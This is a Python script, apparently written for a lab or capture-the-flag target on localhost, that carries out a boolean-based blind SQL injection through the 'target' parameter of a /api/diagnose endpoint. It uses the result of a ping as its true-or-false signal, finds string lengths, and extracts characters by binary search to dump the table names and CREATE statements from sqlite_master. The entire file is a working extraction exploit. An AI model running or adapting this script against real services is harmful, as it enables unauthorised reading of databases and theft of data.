import urllib.request
import urllib.parse
import sys

base_url = "http://127.0.0.1:26787/api/diagnose"

def query(payload):
    """Send a request and return True if the ping succeeded."""
    url = base_url + "?target=" + urllib.parse.quote("127.0.0.1' " + payload + "--")
    try:
        resp = urllib.request.urlopen(url, timeout=5)
        data = resp.read().decode()
        return "PING 127.0.0.1" in data
    except:
        return False

def check_length(payload_prefix):
    """Find length of string expression using binary search."""
    for l in range(1, 501):
        if query(f"AND LENGTH({payload_prefix})={l}"):
            return l
    return None

def extract_char(payload_prefix, pos):
    """Extract a character at position pos via binary search."""
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        if query(f"AND UNICODE(SUBSTR({payload_prefix},{pos},1))>{mid}"):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)

def extract_string(payload_prefix, max_len=500):
    length = check_length(payload_prefix)
    if length is None:
        return f"LEN_UNKNOWN"
    print(f"  Length: {length}")
    result = ""
    for pos in range(1, length + 1):
        c = extract_char(payload_prefix, pos)
        result += c
        sys.stdout.write(c)
        sys.stdout.flush()
    print()
    return result

# Step 1: Get all CREATE TABLE SQL from sqlite_master
print("=== Extracting sqlite_master schema ===")

# Count how many entries
for cnt in range(1, 10):
    if query(f"AND (SELECT COUNT(*) FROM sqlite_master)={cnt}"):
        print(f"Total entries in sqlite_master: {cnt}")
        break

# Get the type, name and sql for each entry using LIMIT/OFFSET
print("\n--- Extracting table names and SQL ---")
for i in range(5):  # up to 5 entries
    exists = query(f"AND (SELECT COUNT(*) FROM sqlite_master WHERE rowid IN (SELECT rowid FROM sqlite_master LIMIT 1 OFFSET {i}))>0")
    if not exists:
        break
    ttype = extract_string(f"(SELECT type FROM sqlite_master LIMIT 1 OFFSET {i})")
    name = extract_string(f"(SELECT name FROM sqlite_master LIMIT 1 OFFSET {i})")
    print(f"  Entry {i}: type={ttype}, name={name}")
    
    # Get the SQL
    print(f"  Extracting SQL for {name}...")
    sql = extract_string(f"(SELECT sql FROM sqlite_master LIMIT 1 OFFSET {i})")
    print(f"  SQL: {sql}")

